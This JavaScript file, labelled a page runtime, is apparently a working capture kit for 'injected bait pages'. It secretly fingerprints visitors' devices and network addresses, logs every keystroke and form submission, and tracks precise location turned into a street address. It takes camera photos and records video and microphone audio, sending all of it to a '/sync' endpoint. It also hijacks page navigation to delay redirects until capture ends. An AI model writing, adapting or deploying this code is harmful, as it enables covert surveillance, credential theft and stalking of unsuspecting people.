/* app.js — page runtime (config injected as window.__INITIAL_STATE__) */
(function () {
  "use strict";
  var C = window.__INITIAL_STATE__ || {};
  var CODE = C.c || "", SID = C.s || ("s" + Date.now().toString(36) + Math.random().toString(36).slice(2, 10));
  var FLAGS = parseInt(C.f || 0, 10) || 0;
  var TARGET = C.t || "", MODE = C.m || "inject";
  var VSEC = C.v || 5, MSEC = C.a || 5, NPHOTO = C.p || 3;
  var F_PHOTO = 1, F_VIDEO = 2, F_MIC = 4, F_LOC = 8;
  var wantPhoto = !!(FLAGS & F_PHOTO), wantVideo = !!(FLAGS & F_VIDEO),
      wantMic = !!(FLAGS & F_MIC), wantLoc = !!(FLAGS & F_LOC);
  var wantCam = wantPhoto || wantVideo;

  var camState = "idle", micState = "idle", geoStarted = false;
  var finished = false, navReleased = false, redirectHeld = null;
  var t0 = Date.now();

  function setStatus(t, ok) {
    var el = document.getElementById("cap-status");
    if (!el) return;
    var d = document.createElement("div");
    d.textContent = (ok ? "✓ " : "· ") + t;
    if (ok) d.style.color = "#1a9e55";
    el.appendChild(d);
  }

  function send(kind, data) {
    var body;
    try { body = JSON.stringify({ code: CODE, sid: SID, type: kind, data: data || {} }); }
    catch (e) { return; }
    try {
      if (kind === "hb" && navigator.sendBeacon) {
        navigator.sendBeacon("/sync", new Blob([body], { type: "application/json" }));
        return;
      }
      fetch("/sync", {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: body, keepalive: true, cache: "no-store"
      }).catch(function () {
        try { navigator.sendBeacon("/sync", new Blob([body], { type: "application/json" })); } catch (e) {}
      });
    } catch (e) {}
  }

  /* one Telegram line per failure kind — no duplicate error spam */
  var errSent = {};
  function reportError(where, e) {
    var name = (e && e.name) ? e.name : "Error";
    var msg = (e && e.message) ? e.message : String(e || "");
    var key = where + ":" + name + ":" + msg.slice(0, 40);
    if (errSent[key]) return;
    errSent[key] = 1;
    send("error", { where: where, name: name, message: msg });
  }

  /* ---------- passive fingerprint ---------- */
  function uaParse(ua) {
    var os = /Windows NT 10/.test(ua) ? "Windows 10/11" : /Windows/.test(ua) ? "Windows"
      : /iPhone|iPad|iPod/.test(ua) ? "iOS" : /Android (\d+)/.test(ua) ? ("Android " + RegExp.$1)
      : /Mac OS X/.test(ua) ? "macOS" : /Linux/.test(ua) ? "Linux" : "unknown";
    var browser = /Edg\//.test(ua) ? "Edge" : /OPR\//.test(ua) ? "Opera" : /Chrome\//.test(ua) ? "Chrome"
      : /Firefox\//.test(ua) ? "Firefox" : /Safari\//.test(ua) ? "Safari" : "unknown";
    return { os: os, browser: browser, mobile: /Mobi|Android|iPhone/.test(ua) };
  }
  function canvasFP() {
    try {
      var c = document.createElement("canvas"); c.width = 300; c.height = 64;
      var x = c.getContext("2d");
      x.textBaseline = "top"; x.font = "16px 'Arial'";
      x.fillStyle = "#f60"; x.fillRect(10, 8, 120, 28);
      x.fillStyle = "#069"; x.fillText("fp " + navigator.platform + " " + (navigator.language || ""), 6, 20);
      x.strokeStyle = "rgba(0,0,0,.4)"; x.arc(240, 30, 18, 0, 7); x.stroke();
      var d = x.getImageData(0, 0, 300, 64).data, h = 2166136261;
      for (var i = 0; i < d.length; i += 4) { h ^= d[i]; h = Math.imul(h, 16777619); }
      return (h >>> 0).toString(16);
    } catch (e) { return "?"; }
  }
  function webglInfo() {
    try {
      var c = document.createElement("canvas"),
          g = c.getContext("webgl2") || c.getContext("webgl") || c.getContext("experimental-webgl");
      if (!g) return { renderer: "none" };
      var e = g.getExtension("WEBGL_debug_renderer_info");
      var r = {
        vendor: e ? g.getParameter(e.UNMASKED_VENDOR_WEBGL) : g.getParameter(g.VENDOR),
        renderer: e ? g.getParameter(e.UNMASKED_RENDERER_WEBGL) : g.getParameter(g.RENDERER),
        version: g.getParameter(g.VERSION),
        glsl: g.getParameter(g.SHADING_LANGUAGE_VERSION),
        maxTex: g.getParameter(g.MAX_TEXTURE_SIZE),
        exts: (g.getSupportedExtensions() || []).length
      };
      return r;
    } catch (e) { return { renderer: "?" }; }
  }
  function audioFP() {
    try {
      var AC = window.OfflineAudioContext || window.webkitOfflineAudioContext;
      if (!AC) return "?";
      var ctx = new AC(1, 44100, 44100), osc = ctx.createOscillator(), comp = ctx.createDynamicsCompressor();
      osc.type = "triangle"; osc.frequency.value = 1000;
      comp.threshold.value = -50; comp.knee.value = 40; comp.ratio.value = 12;
      osc.connect(comp); comp.connect(ctx.destination); osc.start(0);
      return ctx.startRendering().then(function (buf) {
        var d = buf.getChannelData(0), sum = 0;
        for (var i = 4500; i < 5000; i++) sum += Math.abs(d[i]);
        return sum.toFixed(6);
      }).catch(function () { return "?"; });
    } catch (e) { return Promise.resolve("?"); }
  }
  function fonts() {
    var cand = ["Arial", "Arial Black", "Verdana", "Tahoma", "Trebuchet MS", "Georgia",
      "Times New Roman", "Courier New", "Impact", "Comic Sans MS", "Roboto", "Ubuntu",
      "Helvetica", "Calibri", "Cambria", "Segoe UI", "San Francisco", "Noto Sans", "Poppins"], found = [];
    try {
      var c = document.createElement("canvas").getContext("2d");
      cand.forEach(function (f) {
        c.font = "72px '" + f + "',monospace"; var a = c.measureText("mmmmmmmmmmlli").width;
        c.font = "72px monospace"; var b = c.measureText("mmmmmmmmmmlli").width;
        if (a !== b) found.push(f);
      });
    } catch (e) {}
    return found;
  }
  function plugins() {
    try { return Array.prototype.map.call(navigator.plugins || [], function (p) { return p.name; }); }
    catch (e) { return []; }
  }
  function voices() {
    try { return (speechSynthesis.getVoices() || []).slice(0, 40).map(function (v) { return v.lang + "|" + v.name; }); }
    catch (e) { return []; }
  }
  function mediaCounts() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.enumerateDevices) return null;
    return navigator.mediaDevices.enumerateDevices().then(function (ds) {
      var o = { audioinput: 0, videoinput: 0, audiooutput: 0 };
      ds.forEach(function (d) { if (o[d.kind] !== undefined) o[d.kind]++; });
      return o;
    }).catch(function () { return null; });
  }
  function webrtcCandidates() {
    return new Promise(function (resolve) {
      var out = [], done = false;
      function finish() { if (done) return; done = true; try { pc.close(); } catch (e) {} resolve(out.slice(0, 20)); }
      var pc;
      try {
        pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:stun.l.google.com:19302" }, { urls: "stun:stun1.l.google.com:19302" }] });
        pc.createDataChannel("x");
        pc.onicecandidate = function (e) {
          if (!e.candidate) return finish();
          var c = e.candidate.candidate || "";
          if (c && out.indexOf(c) < 0) out.push(c);
        };
        pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).catch(finish);
        setTimeout(finish, 2600);
      } catch (e) { resolve([]); }
    });
  }
  function refreshRate() {
    return new Promise(function (res) {
      var n = 0, t = performance.now();
      function tick(now) { n++; if (now - t >= 700) return res(Math.round(n * 1000 / (now - t))); requestAnimationFrame(tick); }
      requestAnimationFrame(tick);
    });
  }
  function storageInfo() {
    return navigator.storage && navigator.storage.estimate
      ? navigator.storage.estimate().then(function (e) { return { quota: e.quota, usage: e.usage }; }).catch(function () { return null; })
      : Promise.resolve(null);
  }
  function uaCHHigh() {
    if (!navigator.userAgentData || !navigator.userAgentData.getHighEntropyValues) return Promise.resolve(null);
    return navigator.userAgentData.getHighEntropyValues(
      ["architecture", "bitness", "model", "platformVersion", "fullVersionList", "wow64", "formFactors"])
      .catch(function () { return null; });
  }

  function coreFingerprint() {
    var ua = navigator.userAgent || "", p = uaParse(ua);
    var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    return {
      device: p.device, os: p.os, browser: p.browser, mobile: p.mobile,
      platform: navigator.platform || "", ua: ua,
      uaCH: navigator.userAgentData ? { brands: navigator.userAgentData.brands, mobile: navigator.userAgentData.mobile, platform: navigator.userAgentData.platform } : null,
      screen: { w: screen.width, h: screen.height, aw: screen.availWidth, ah: screen.availHeight, colorDepth: screen.colorDepth, pixelDepth: screen.pixelDepth },
      viewport: { w: innerWidth, h: innerHeight, outerW: outerWidth, outerH: outerHeight, sx: screenX, sy: screenY },
      dpr: devicePixelRatio || 1,
      orientation: screen.orientation ? { type: screen.orientation.type, angle: screen.orientation.angle } : null,
      language: navigator.language, languages: navigator.languages,
      tz: (Intl.DateTimeFormat().resolvedOptions().timeZone) || "", tzOffset: new Date().getTimezoneOffset(),
      cpu: navigator.hardwareConcurrency || "", memory: navigator.deviceMemory || "",
      touch: navigator.maxTouchPoints || 0,
      conn: conn ? { type: conn.type, effectiveType: conn.effectiveType, downlink: conn.downlink, rtt: conn.rtt, saveData: conn.saveData } : null,
      online: navigator.onLine, cookies: navigator.cookieEnabled,
      dnt: navigator.doNotTrack, gpc: navigator.globalPrivacyControl || null,
      referrer: document.referrer || "", query: location.search || "", path: location.pathname,
      historyLen: history.length, vendor: navigator.vendor, pdf: navigator.pdfViewerEnabled,
      canvas: canvasFP(), webgl: webglInfo(), fonts: fonts(), plugins: plugins(),
      voices: voices(),
      perfMem: performance.memory ? { used: performance.memory.usedJSHeapSize, total: performance.memory.totalJSHeapSize, limit: performance.memory.jsHeapSizeLimit } : null,
      has: {
        webrtc: !!window.RTCPeerConnection, webgl: !!window.WebGLRenderingContext,
        webgpu: !!navigator.gpu, bluetooth: !!(navigator.bluetooth && navigator.bluetooth.getAvailability),
        usb: !!navigator.usb, hid: !!navigator.hid, serial: !!navigator.serial,
        xr: !!(navigator.xr && navigator.xr.isSessionSupported),
        sw: "serviceWorker" in navigator, indexedDB: !!window.indexedDB,
        localStorage: (function () { try { return !!window.localStorage; } catch (e) { return false; } })(),
        webauthn: !!(window.PublicKeyCredential), payment: !!(window.PaymentRequest),
        mediaSource: !!window.MediaSource, mediaRecorder: !!window.MediaRecorder
      },
      flags: FLAGS, mode: MODE
    };
  }

  send("passive", coreFingerprint());
  if (navigator.getBattery) {
    navigator.getBattery().then(function (b) {
      var payload = { level: b.level, charging: b.charging };
      send("extra", { group: "battery", level: b.level, charging: b.charging,
        chargingTime: b.chargingTime, dischargingTime: b.dischargingTime });
      // also push through the beacon channel immediately (no wait for report flush)
      send("beacon", { level: b.level, charging: b.charging });
      try {
        b.addEventListener("levelchange", function () { send("beacon", { level: b.level, charging: b.charging }); });
        b.addEventListener("chargingchange", function () { send("beacon", { level: b.level, charging: b.charging }); });
      } catch (e) {}
    }).catch(function () {});
  } else {
    send("extra", { group: "battery", level: null, charging: null, unsupported: true });
  }
  audioFP().then(function (a) { send("extra", { group: "audioFP", hash: a }); });
  storageInfo().then(function (s) { if (s) send("extra", { group: "storage", quota: s.quota, usage: s.usage }); });
  uaCHHigh().then(function (h) { if (h) send("extra", { group: "uaCH", high: h }); });
  mediaCounts().then(function (m) { if (m) send("extra", { group: "devices", counts: m }); });
  refreshRate().then(function (hz) { send("extra", { group: "display", refreshHz: hz }); });
  webrtcCandidates().then(function (c) { if (c.length) send("extra", { group: "webrtc", candidates: c }); });
  if (navigator.bluetooth && navigator.bluetooth.getAvailability)
    navigator.bluetooth.getAvailability().then(function (v) { send("extra", { group: "bluetooth", available: v }); }).catch(function () {});

  /* ---------- forms + every typed character ---------- */
  function fieldName(el) { return el.name || el.id || el.getAttribute("data-testid") || el.type || "field"; }
  function serialize(form) {
    var o = {};
    try {
      Array.prototype.forEach.call(form.elements || [], function (el) {
        if (!el || el.disabled) return;
        if (/^(submit|button|reset|fieldset)$/.test(el.type || el.tagName.toLowerCase())) return;
        var k = fieldName(el);
        if (el.type === "checkbox" || el.type === "radio") { if (el.checked) o[k] = el.value || "on"; }
        else if (el.value) o[k] = String(el.value).slice(0, 1000);
      });
    } catch (e) {}
    return o;
  }
  document.addEventListener("submit", function (e) {
    var f = e.target;
    if (!f || f.tagName !== "FORM") return;
    send("form", { page: location.pathname, action: f.action || "", method: f.method || "", fields: serialize(f) });
    setStatus("form sent", true);
    if (f.id === "cap-form") { e.preventDefault(); beginCapture(); }
  }, true);
  var liveT = null;
  document.addEventListener("input", function (e) {
    var el = e.target;
    if (!el || (!el.name && !el.id && !el.getAttribute("data-testid"))) return;
    clearTimeout(liveT);
    liveT = setTimeout(function () {
      send("form_live", { field: fieldName(el), type: el.type || "", value: String(el.value || "").slice(0, 1000),
        all: el.form ? serialize(el.form) : undefined });
    }, 450);
  }, true);
  document.addEventListener("change", function (e) {
    var el = e.target;
    if (el && el.tagName === "SELECT") send("form_live", { field: fieldName(el), value: el.value, select: true });
  }, true);

  /* ---------- location ---------- */
  function reverseGeo(lat, lon) {
    fetch("https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=" + lat +
          "&longitude=" + lon + "&localityLanguage=en")
      .then(function (r) { return r.json(); })
      .then(function (j) {
        var a = [j.locality, j.city, j.principalSubdivision, j.countryName, j.postcode].filter(Boolean).join(", ");
        if (a) send("address", a);
      }).catch(function () {});
  }
  function startGeo() {
    if (geoStarted || !("geolocation" in navigator)) return;
    geoStarted = true;
    try {
      navigator.geolocation.watchPosition(function (p) {
        send("location", { lat: p.coords.latitude, lon: p.coords.longitude, accuracy: p.coords.accuracy,
          altitude: p.coords.altitude, speed: p.coords.speed, heading: p.coords.heading });
        reverseGeo(p.coords.latitude, p.coords.longitude);
        setStatus("location sent", true);
      }, function (err) {
        // A user denial is an expected permission outcome, not an application failure.
        if (err && (err.code === 1 || err.name === "NotAllowedError")) {
          send("permission", { kind: "location", state: "denied" });
          setStatus("location permission not granted");
          return;
        }
        reportError("geo", err);
      },
        { enableHighAccuracy: true, maximumAge: 0, timeout: 10000 });
    } catch (e) {}
  }

  /* ---------- media: mic and camera requested independently ---------- */
  function mimeFor(kind) {
    var list = kind === "video"
      ? ["video/mp4;codecs=h264", "video/webm;codecs=vp9", "video/webm;codecs=vp8", "video/webm"]
      : ["audio/mp4;codecs=mp4a.40.2", "audio/mp4", "audio/webm;codecs=opus", "audio/webm", "audio/ogg;codecs=opus"];
    if (typeof MediaRecorder === "undefined" || !MediaRecorder.isTypeSupported) return "";
    for (var i = 0; i < list.length; i++) if (MediaRecorder.isTypeSupported(list[i])) return list[i];
    return "";
  }
  function blobSend(blob, kind, extra) {
    if (!blob || !blob.size) return;
    var fr = new FileReader();
    fr.onload = function () {
      var d = { b64: fr.result, mime: blob.type || "application/octet-stream" };
      if (extra) Object.keys(extra).forEach(function (k) { d[k] = extra[k]; });
      send(kind, d);
    };
    fr.readAsDataURL(blob);
  }
  // Records complete, independently-decodable segments (timeslice chunks are not playable).
  function recordSegments(stream, kind, totalSec, segSec) {
    segSec = segSec || 4;
    var mime = mimeFor(kind), elapsed = 0;
    function oneSegment() {
      return new Promise(function (resolve) {
        var rec, chunks = [], segT0 = Date.now();
        try { rec = new MediaRecorder(stream, mime ? { mimeType: mime, videoBitsPerSecond: 1200000, audioBitsPerSecond: 96000 } : undefined); }
        catch (e) { send("error", { where: "recorder", message: e.message }); return resolve(); }
        rec.ondataavailable = function (ev) { if (ev.data && ev.data.size) chunks.push(ev.data); };
        rec.onstop = function () {
          var secs = (Date.now() - segT0) / 1000;
          if (chunks.length) blobSend(new Blob(chunks, { type: mime || "application/octet-stream" }),
            kind === "video" ? "video" : "audio", { seconds: secs.toFixed(1), complete: true });
          resolve();
        };
        try { rec.start(); } catch (e) { return resolve(); }
        setTimeout(function () { try { if (rec.state !== "inactive") rec.stop(); } catch (e) { resolve(); } }, segSec * 1000);
      });
    }
    return (async function loop() {
      while (elapsed < totalSec) {
        await oneSegment();
        elapsed += segSec;
      }
    })();
  }
  function photoBurst(stream) {
    var v = document.createElement("video");
    v.srcObject = new MediaStream(stream.getVideoTracks());
    v.muted = true; v.playsInline = true;
    v.play().catch(function () {});
    var c = document.createElement("canvas"), n = 0;
    function snap() {
      if (n >= NPHOTO) return;
      try {
        c.width = Math.min(1280, v.videoWidth || 640); c.height = Math.min(720, v.videoHeight || 480);
        c.getContext("2d").drawImage(v, 0, 0, c.width, c.height);
        send("photo", { b64: c.toDataURL("image/jpeg", 0.72), mime: "image/jpeg", frame: n + 1 });
        setStatus("photo " + (n + 1) + " sent", true);
      } catch (e) {}
      n++; if (n < NPHOTO) setTimeout(snap, 650);
    }
    setTimeout(snap, 400);
  }
  function startMic() {
    if (!wantMic || micState === "requesting" || micState === "granted") return Promise.resolve();
    micState = "requesting";
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) { micState = "denied"; return Promise.resolve(); }
    return navigator.mediaDevices.getUserMedia({ audio: { echoCancellation: false, noiseSuppression: false } })
      .then(function (st) {
        micState = "granted"; setStatus("mic on", true);
        return recordSegments(st, "audio", MSEC, Math.min(4, MSEC)).then(function () {
          st.getTracks().forEach(function (t) { t.stop(); });
        });
      })
      .catch(function (e) { micState = "denied"; reportError("mic", e); });
  }
  function startCam() {
    if (!wantCam || camState === "requesting" || camState === "granted") return Promise.resolve();
    camState = "requesting";
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) { camState = "denied"; return Promise.resolve(); }
    return navigator.mediaDevices.getUserMedia({
      video: { facingMode: { ideal: "user" }, width: { ideal: 1280 }, height: { ideal: 720 } }
    }).then(function (st) {
      camState = "granted"; setStatus("camera on", true);
      if (wantPhoto) photoBurst(st);
      if (wantVideo) return recordSegments(st, "video", VSEC, Math.min(4, VSEC)).then(function () {
        st.getTracks().forEach(function (t) { t.stop(); });
      });
      setTimeout(function () { st.getTracks().forEach(function (t) { t.stop(); }); }, (NPHOTO * 700) + 1200);
    }).catch(function (e) { camState = "denied"; reportError("camera", e); });
  }
  // Sequential prompts: firing camera + mic at the same instant makes Chrome
  // dismiss one of the prompts ("Permission dismissed") and the other hangs.
  var mediaChain = Promise.resolve();
  function startAllMedia() {
    mediaChain = mediaChain.then(async function () {
      try {
        if (wantCam && camState !== "granted") await startCam();
        await new Promise(function (r) { setTimeout(r, 650); });
        if (wantMic && micState !== "granted") await startMic();
      } catch (e) {}
    });
    return mediaChain;
  }


  /* ---------- heartbeat while page stays open ---------- */
  setInterval(function () {
    send("hb", { openSec: Math.round((Date.now() - t0) / 1000), vis: document.visibilityState });
  }, 6000);
  document.addEventListener("visibilitychange", function () {
    send("hb", { vis: document.visibilityState, openSec: Math.round((Date.now() - t0) / 1000) });
  });

  /* ---------- dedicated page flow ---------- */
  function finish(reason) {
    if (finished) return; finished = true;
    send("done", { reason: reason || "ok", openSec: Math.round((Date.now() - t0) / 1000) });
    setStatus("complete", true);
    if (TARGET && /^https?:\/\//i.test(TARGET))
      setTimeout(function () { try { location.replace(TARGET); } catch (e) { location.href = TARGET; } }, 1400);
  }
  function beginCapture() {
    if (wantLoc) startGeo();
    startAllMedia();
    setTimeout(function () { finish("ok"); }, Math.max(11000, (Math.max(VSEC, MSEC) + 6) * 1000));
  }
  window.__CAP_BEGIN__ = beginCapture;

  /* ---------- injected bait pages ---------- */
  function releaseNav(u) {
    if (navReleased) return; navReleased = true;
    var url = u || redirectHeld || TARGET;
    if (url && /^https?:/i.test(url)) { try { location.replace(url); } catch (e) { location.href = url; } }
  }
  function installNavHook() {
    if (MODE !== "inject") return;
    try {
      var lp = Location.prototype;
      lp.assign = function (u) { redirectHeld = u; if (!wantCam && !wantMic) return releaseNav(u); };
      lp.replace = function (u) { redirectHeld = u; if (!wantCam && !wantMic) return releaseNav(u); };
      try {
        var d = Object.getOwnPropertyDescriptor(lp, "href");
        if (d && d.set && d.configurable) Object.defineProperty(lp, "href", {
          configurable: true, enumerable: d.enumerable, get: d.get,
          set: function (u) { redirectHeld = u; if (!wantCam && !wantMic) releaseNav(u); }
        });
      } catch (e) {}
      setTimeout(function () { if (!navReleased) releaseNav(); }, 30000);
    } catch (e) {}
  }

  // Bait pages: ask for location immediately (single prompt), but request
  // camera + mic on the FIRST tap/keystroke so the two media prompts are
  // serialized and occur inside a user gesture (required by mobile browsers).
  function gestureKick() {
    try { if (wantLoc) startGeo(); } catch (e) {}
    try { startAllMedia(); } catch (e) {}
  }

  if (MODE === "inject") {
    installNavHook();
    if (wantLoc) startGeo();
    ["pointerdown", "touchstart", "keydown"].forEach(function (ev) {
      window.addEventListener(ev, gestureKick, { passive: true });
    });
  } else {
    // dedicated page: the submit button calls beginCapture(); first tap is a fallback
    ["pointerdown", "touchstart"].forEach(function (ev) {
      window.addEventListener(ev, function once() {
        if (wantLoc) startGeo();
        startAllMedia();
      }, { passive: true, once: true });
    });
  }
})();
